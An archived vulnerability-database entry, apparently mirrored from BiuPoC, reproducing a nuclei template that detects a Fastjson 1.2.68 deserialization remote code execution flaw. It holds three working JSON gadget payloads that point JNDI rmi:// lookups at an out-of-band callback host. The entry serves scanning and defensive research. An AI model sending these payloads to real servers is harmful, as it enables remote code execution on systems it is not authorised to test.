---
title: 'fastjson-1-2-68-rce: Fastjson 1.2.68 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-68-rce.yaml
biupoc_url: https://poc.biu.life/ti/gdimZ5WtQ_Q6aogN0xR72H0Y7xr5DmsDLPj079Ls7xolywE_2s3Of-Tn9bN34R15RvbkNqj4rETMlfSRKHd0EVflRK56CQJ5H0LIvj6cnw
references:
- https://nsfocusglobal.com/fastjson-1-2-68-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://s4e.io/tools/fastjson-1-2-68-rce-vulnerability-detection-scanner
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fastjson-1-2-68-rce.yaml
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/Y4er/fastjson-bypass-autotype-1.2.68
- https://cloud.tencent.com/developer/article/1957185
- https://www.huaweicloud.com/intl/en-us/notice/20200530105656853.html
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1695&id=1825
---

# fastjson-1-2-68-rce: Fastjson 1.2.68 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gdimZ5WtQ_Q6aogN0xR72H0Y7xr5DmsDLPj079Ls7xolywE_2s3Of-Tn9bN34R15RvbkNqj4rETMlfSRKHd0EVflRK56CQJ5H0LIvj6cnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.68 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-68-rce

info:
  name: Fastjson 1.2.68 - Remote Code Execution
  author: zh
  severity: critical
  description: |
    Fastjson 1.2.68 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 3
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"org.apache.shiro.jndi.JndiObjectFactory",
           "resourceName":"rmi://{{interactsh-url}}/Exploit"
        }
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"org.apache.ignite.cache.jta.jndi.CacheJndiTmLookup",
           "jndiNames":"rmi://{{interactsh-url}}/Exploit"
        }
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"br.com.anteros.dbcp.AnterosDBCPConfig",
           "metricRegistry":"rmi://{{interactsh-url}}/Exploit"
        }

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4a0a0047304502200cdbd56d0c3e20d45c7a94698d9aba44aa82a132e72e186c7b20a9c067aa5daf0221008c96b1758d172402ece19ae01bcf66153ead99c638f2818b80a947a42fb63ea0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-68-rce-fastjson-1-2-68-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-68-rce-fastjson-1-2-68-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-68-rce.yaml
- https://nsfocusglobal.com/fastjson-1-2-68-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://s4e.io/tools/fastjson-1-2-68-rce-vulnerability-detection-scanner
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fastjson-1-2-68-rce.yaml
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/Y4er/fastjson-bypass-autotype-1.2.68
- https://cloud.tencent.com/developer/article/1957185
- https://www.huaweicloud.com/intl/en-us/notice/20200530105656853.html
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1695&id=1825
